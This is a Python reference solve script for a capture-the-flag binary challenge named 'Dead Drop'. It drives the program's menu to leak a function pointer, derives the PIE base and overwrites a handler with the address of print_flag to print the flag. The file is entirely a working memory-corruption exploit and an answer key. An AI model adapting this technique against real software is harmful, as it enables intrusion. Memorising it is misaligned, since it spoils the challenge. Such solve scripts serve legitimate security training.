#!/usr/bin/env python3
import argparse
import os
import re
import select
import socket
import struct
import subprocess
import time
from pathlib import Path

PROMPT = b"> "


class Tube:
    def __init__(self, proc=None, sock=None):
        self.proc = proc
        self.sock = sock
        self.buf = bytearray()

    def _recv(self, n=4096):
        if self.sock is not None:
            return self.sock.recv(n)
        return os.read(self.proc.stdout.fileno(), n)

    def send(self, data):
        if isinstance(data, str):
            data = data.encode()
        if self.sock is not None:
            self.sock.sendall(data)
        else:
            self.proc.stdin.write(data)
            self.proc.stdin.flush()

    def recv_until(self, marker, timeout=3.0):
        deadline = time.time() + timeout
        while marker not in self.buf:
            if time.time() > deadline:
                raise TimeoutError(f"timed out waiting for {marker!r}; got {bytes(self.buf)!r}")
            chunk = self._recv(4096)
            if not chunk:
                raise EOFError(bytes(self.buf))
            self.buf.extend(chunk)
        idx = self.buf.index(marker) + len(marker)
        out = bytes(self.buf[:idx])
        del self.buf[:idx]
        return out

    def recv_some(self, timeout=1.0):
        end = time.time() + timeout
        out = bytearray(self.buf)
        self.buf.clear()
        while time.time() < end:
            remaining = max(0.01, end - time.time())
            try:
                if self.sock is not None:
                    self.sock.settimeout(remaining)
                    chunk = self.sock.recv(4096)
                else:
                    ready, _, _ = select.select([self.proc.stdout], [], [], remaining)
                    if not ready:
                        break
                    chunk = os.read(self.proc.stdout.fileno(), 4096)
            except (socket.timeout, TimeoutError):
                break
            if not chunk:
                break
            out.extend(chunk)
            if b"GCTF26{" in out:
                break
        return bytes(out)


def symbols(binary):
    out = subprocess.check_output(["nm", "-an", str(binary)], text=True)
    wanted = {}
    for line in out.splitlines():
        parts = line.split()
        if len(parts) >= 3 and parts[2] in {"courier_normal", "print_flag"}:
            wanted[parts[2]] = int(parts[0], 16)
    missing = {"courier_normal", "print_flag"} - wanted.keys()
    if missing:
        raise RuntimeError(f"missing symbols: {sorted(missing)}")
    return wanted


def choice(tube, value):
    tube.recv_until(PROMPT)
    tube.send(f"{value}\n")


def create_drop(tube, label):
    choice(tube, 1)
    tube.recv_until(b"Label length (0-19): ")
    tube.send(f"{len(label)}\n".encode())
    tube.recv_until(b"Label: ")
    tube.send(label + b"\n")
    return tube.recv_until(b".\n")


def edit_drop(tube, idx, data):
    choice(tube, 2)
    tube.recv_until(b"Drop id: ")
    tube.send(f"{idx}\n")
    tube.recv_until(b"Bytes to write (0-72): ")
    tube.send(f"{len(data)}\n")
    tube.recv_until(b"Data: ")
    tube.send(data + b"\n")
    tube.recv_until(b"Drop updated.\n")


def exploit(tube, binary):
    sym = symbols(binary)

    create_drop(tube, b"alpha")
    create_drop(tube, b"bravo")

    choice(tube, 3)
    tube.recv_until(b"Drop id: ")
    tube.send("1\n")
    tube.recv_until(b"Drop sealed.\n")

    edit_drop(tube, 0, b"A" * 72)

    choice(tube, 4)
    tube.recv_until(b"Drop id: ")
    tube.send("1\n")
    tube.recv_until(b"receipt was not revoked.\n")

    choice(tube, 5)
    tube.recv_until(b"Job title length (0-31): ")
    tube.send("0\n")
    tube.recv_until(b"Title: ")
    tube.send(b"\n")
    tube.recv_until(b"scheduled.\n")

    choice(tube, 6)
    tube.recv_until(b"Job id: ")
    tube.send("0\n")
    leak = tube.recv_until(PROMPT)
    match = re.search(rb"Handler: (0x[0-9a-fA-F]+)", leak)
    if not match:
        raise RuntimeError(f"no handler leak in {leak!r}")
    leaked_handler = int(match.group(1), 16)

    pie_base = leaked_handler - sym["courier_normal"]
    print_flag = pie_base + sym["print_flag"]
    print(f"[+] courier_normal leak: {leaked_handler:#x}")
    print(f"[+] PIE base:            {pie_base:#x}")
    print(f"[+] print_flag:          {print_flag:#x}")

    tube.send("2\n")
    tube.recv_until(b"Drop id: ")
    tube.send("1\n")
    tube.recv_until(b"Bytes to write (0-72): ")
    payload = b"B" * 8 + struct.pack("<Q", print_flag)
    tube.send(f"{len(payload)}\n")
    tube.recv_until(b"Data: ")
    tube.send(payload + b"\n")
    tube.recv_until(b"Drop updated.\n")

    choice(tube, 7)
    tube.recv_until(b"Job id: ")
    tube.send("0\n")
    out = tube.recv_some()
    print(out.decode(errors="replace"), end="")
    if b"GCTF26{" not in out:
        raise RuntimeError("exploit completed but did not print a flag")


def main():
    parser = argparse.ArgumentParser(description="Reference solve for Dead Drop")
    parser.add_argument("--binary", default=str(Path(__file__).resolve().parents[1] / "dist" / "chall"))
    parser.add_argument("--flag-path")
    parser.add_argument("--host")
    parser.add_argument("--port", type=int, default=31337)
    args = parser.parse_args()

    binary = Path(args.binary).resolve()
    if args.host:
        sock = socket.create_connection((args.host, args.port), timeout=3.0)
        tube = Tube(sock=sock)
    else:
        env = os.environ.copy()
        if args.flag_path:
            env["FLAG_PATH"] = str(Path(args.flag_path).resolve())
        proc = subprocess.Popen(
            [str(binary)],
            cwd=str(binary.parent.parent),
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            env=env,
        )
        tube = Tube(proc=proc)
    exploit(tube, binary)


if __name__ == "__main__":
    main()
